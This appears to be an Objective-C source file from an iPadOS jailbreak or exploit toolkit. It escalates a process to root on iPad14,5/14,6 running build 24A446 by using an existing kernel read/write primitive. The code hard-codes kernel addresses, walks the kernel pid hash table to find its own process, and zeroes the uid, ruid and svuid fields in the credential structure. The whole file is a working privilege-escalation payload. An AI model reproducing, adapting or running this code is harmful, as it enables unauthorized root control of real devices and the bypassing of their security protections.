// iPad14,5 / iPad14,6 on iPadOS 27.0.1 (24A446) root escalation over Terminus KRW.
//
// Static addresses are pre-KASLR VAs from kernelcache.release.ipad14
// (sha256 9bb7bb12...d449e5a). Evidence for each offset is in
// work/ipad14_5_offsets_notes.md.
//
// The bulk (host_statistics64 acknowledgement) session is deliberately NOT
// used here: on iPad14,6 it crashed aned in AppleH11ANEInterface during the
// first bulk write. This path uses only the plain sealed clean read/write
// carriers and keeps the number of ANE operations minimal:
//
//   pid_hash_descriptor -> bucket -> link-0x40 (pid) -> proc
//   proc+0x18 (p_ro) -> p_ro+0x30 (ucred)
//   ucred+0x18 (uid|ruid), ucred+0x20 (svuid|ngroups)
//   one or two exact qword stores on ucred.

#import "ipad14_5_root.h"

#import <errno.h>
#import <stdarg.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>

static const uint64_t kIPad145StaticKernelBase = 0xfffffe000700c000ULL;
static const uint64_t kIPad145PidHashDescriptor = 0xfffffe000b6fb1f8ULL;

static const uint64_t kProcRo = 0x18;
static const uint64_t kProcPid = 0x60;
static const uint64_t kProcRoUcred = 0x30;

static const uint64_t kUcredQ18 = 0x18; // uid (low32) | ruid (high32)
static const uint64_t kUcredQ20 = 0x20; // svuid (low32) | ngroups (high32)

static BOOL SysctlEquals(const char *name, const char *expected)
{
    char value[64] = {0};
    size_t size = sizeof(value);
    if (sysctlbyname(name, value, &size, NULL, 0) != 0 || size == 0) {
        return NO;
    }
    value[sizeof(value) - 1] = '\0';
    return strcmp(value, expected) == 0;
}

BOOL KRWIPad14RootProfileMatches(void)
{
    return (SysctlEquals("hw.machine", "iPad14,5") ||
            SysctlEquals("hw.machine", "iPad14,6")) &&
           SysctlEquals("kern.osversion", "24A446");
}

static BOOL IsKernelPointer(uint64_t value)
{
    if (value == 0) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL;
}

static void Emit(krw_log_block_t logger, NSString *format, ...)
{
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static BOOL Read64(uint64_t address, uint64_t *out, krw_log_block_t logger,
                   NSString *label)
{
    uint64_t value = 0;
    int status = krw_kreadbuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL read %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    *out = value;
    Emit(logger, @"ROOT read %@ @%#llx = %#llx", label,
         (unsigned long long)address, (unsigned long long)value);
    return YES;
}

static BOOL Write64Exact(uint64_t address, uint64_t value, krw_log_block_t logger,
                         NSString *label)
{
    int status = krw_kwrite64_exact(address, value);
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL write %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    Emit(logger, @"ROOT wrote %@ @%#llx = %#llx", label,
         (unsigned long long)address, (unsigned long long)value);
    return YES;
}

// proc_find's hash: pid ^= pid >> 16; *0x7feb352d; ^= >>15; *0x846ca68b; ^= >>16.
static uint32_t ProcPIDHash(uint32_t pid)
{
    uint32_t x = pid ^ (pid >> 16);
    x *= 0x7feb352dU;
    x ^= x >> 15;
    x *= 0x846ca68bU;
    return x ^ (x >> 16);
}

// Mirrors proc_find's bucket walk:
//   desc = *pid_hash_descriptor;
//   shift = (desc >> 48) & 0x3f; table = desc | 0xff000000000000;
//   bucket = hash & (-1ULL >> shift); entry = table[bucket];
//   link points at proc + 0xa0; pid is at link - 0x40; next is *link.
static BOOL FindProcByHash(uint64_t slide, pid_t wanted, uint64_t *out,
                           krw_log_block_t logger)
{
    uint64_t descAddr = kIPad145PidHashDescriptor + slide;
    uint64_t desc = 0;
    if (!Read64(descAddr, &desc, logger, @"pid_hash_descriptor")) {
        return NO;
    }
    uint32_t shift = (uint32_t)((desc >> 48) & 0x3f);
    uint64_t table = desc | 0xff000000000000ULL;
    if (shift < 32 || shift > 60 || !IsKernelPointer(table)) {
        Emit(logger, @"ROOT FAIL pid hash descriptor unexpected: desc=%#llx shift=%u table=%#llx",
             (unsigned long long)desc, shift, (unsigned long long)table);
        return NO;
    }
    uint64_t mask = 0xffffffffffffffffULL >> shift;
    uint32_t hash = ProcPIDHash((uint32_t)wanted);
    uint32_t bucket = hash & (uint32_t)mask;
    uint64_t slotAddr = table + ((uint64_t)bucket << 3);
    Emit(logger, @"ROOT hash desc=%#llx shift=%u table=%#llx mask=%#llx pid=%d hash=%#x bucket=%u slot=%#llx",
         (unsigned long long)desc, shift, (unsigned long long)table,
         (unsigned long long)mask, wanted, hash, bucket,
         (unsigned long long)slotAddr);

    uint64_t link = 0;
    if (krw_kreadbuf(slotAddr, &link, sizeof(link)) != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL hash slot read @%#llx: %@",
             (unsigned long long)slotAddr, krw_last_error() ?: @"?");
        return NO;
    }
    for (int hop = 0; hop < 32 && link != 0; hop++) {
        if (!IsKernelPointer(link)) {
            Emit(logger, @"ROOT FAIL hash chain stopped at hop %d: link=%#llx not kernel",
                 hop, (unsigned long long)link);
            return NO;
        }
        uint32_t pid = 0;
        if (krw_kreadbuf(link - 0x40, &pid, sizeof(pid)) != KRWStatusOK) {
            Emit(logger, @"ROOT FAIL hash pid read at %#llx: %@",
                 (unsigned long long)(link - 0x40), krw_last_error() ?: @"?");
            return NO;
        }
        if (pid == (uint32_t)wanted) {
            uint64_t proc = link - 0xa0;
            Emit(logger, @"ROOT found pid %d at proc %#llx via pid hash (bucket %u, hop %d)",
                 wanted, (unsigned long long)proc, bucket, hop);
            if (out) *out = proc;
            return YES;
        }
        uint64_t next = 0;
        if (krw_kreadbuf(link, &next, sizeof(next)) != KRWStatusOK) {
            Emit(logger, @"ROOT FAIL hash next read at %#llx: %@",
                 (unsigned long long)link, krw_last_error() ?: @"?");
            return NO;
        }
        link = next;
    }
    Emit(logger, @"ROOT FAIL pid %d not found in pid hash bucket %u", wanted, bucket);
    return NO;
}

int KRWIPad145EscalateToRoot(krw_log_block_t logger)
{
    if (!KRWIPad14RootProfileMatches()) {
        Emit(logger, @"ROOT skipped: profile is not iPad14,5/14,6 on 24A446");
        return KRWStatusInvalidArgument;
    }
    if (!krw_is_ready()) {
        Emit(logger, @"ROOT skipped: KRW is not ready");
        return KRWStatusNotReady;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    if (info.kernelBase != kIPad145StaticKernelBase + slide) {
        Emit(logger, @"ROOT FAIL base mismatch: info=%#llx expected=%#llx (slide %#llx)",
             (unsigned long long)info.kernelBase,
             (unsigned long long)(kIPad145StaticKernelBase + slide),
             (unsigned long long)slide);
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT session base=%#llx slide=%#llx caps=%#llx mode=clean",
         (unsigned long long)info.kernelBase, (unsigned long long)info.kernelSlide,
         (unsigned long long)info.capabilities);

    uid_t realUid = getuid();
    gid_t realGid = getgid();
    Emit(logger, @"ROOT before: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)realUid, (unsigned)geteuid(), (unsigned)realGid,
         (unsigned)getegid());

    uint64_t selfProc = 0;
    if (!FindProcByHash(slide, getpid(), &selfProc, logger)) {
        return KRWStatusVerificationFailed;
    }
    uint64_t selfRo = 0, selfCred = 0;
    if (!Read64(selfProc + kProcRo, &selfRo, logger, @"self.p_ro") ||
        !IsKernelPointer(selfRo) ||
        !Read64(selfRo + kProcRoUcred, &selfCred, logger, @"self.p_ucred") ||
        !IsKernelPointer(selfCred)) {
        Emit(logger, @"ROOT FAIL: self proc/ro/ucred chain invalid");
        return KRWStatusVerificationFailed;
    }

    uint64_t q18 = 0, q20 = 0;
    if (!Read64(selfCred + kUcredQ18, &q18, logger, @"cred.q18") ||
        !Read64(selfCred + kUcredQ20, &q20, logger, @"cred.q20")) {
        return KRWStatusVerificationFailed;
    }
    uint32_t uid = (uint32_t)q18;
    uint32_t ruid = (uint32_t)(q18 >> 32);
    uint32_t svuid = (uint32_t)q20;
    uint32_t ngroups = (uint32_t)(q20 >> 32);
    BOOL uidLayout = uid == (uint32_t)realUid && ruid == (uint32_t)realUid &&
                     svuid == (uint32_t)realUid;
    Emit(logger, @"ROOT cred fields: uid=%u ruid=%u svuid=%u ngroups=%u; layout=%@",
         uid, ruid, svuid, ngroups, uidLayout ? @"MATCH" : @"MISMATCH");

    if (!uidLayout) {
        Emit(logger, @"ROOT FAIL: ucred uid layout does not match getuid()=%u",
             (unsigned)realUid);
        return KRWStatusVerificationFailed;
    }

    // One qword zeroes both effective/real uid fields.
    if (!Write64Exact(selfCred + kUcredQ18, 0, logger, @"cred.q18.uid/ruid=0")) {
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT after q18 write: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
         (unsigned)getegid());
    if (geteuid() == 0 && getuid() == 0) {
        Emit(logger, @"KRW_API ROOT PASS uid=0 euid=0 gid=%u egid=%u (q18)",
             (unsigned)getgid(), (unsigned)getegid());
        return KRWStatusOK;
    }

    // Clear saved uid while preserving ngroups in the upper dword.
    if (!Write64Exact(selfCred + kUcredQ20, q20 & 0xffffffff00000000ULL,
                      logger, @"cred.q20.svuid=0")) {
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT after q20 write: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
         (unsigned)getegid());
    if (geteuid() == 0 && getuid() == 0) {
        Emit(logger, @"KRW_API ROOT PASS uid=0 euid=0 gid=%u egid=%u (q18+q20)",
             (unsigned)getgid(), (unsigned)getegid());
        return KRWStatusOK;
    }
    Emit(logger, @"ROOT FAIL: euid is still %u after q18+q20 writes",
         (unsigned)geteuid());
    return KRWStatusVerificationFailed;
}
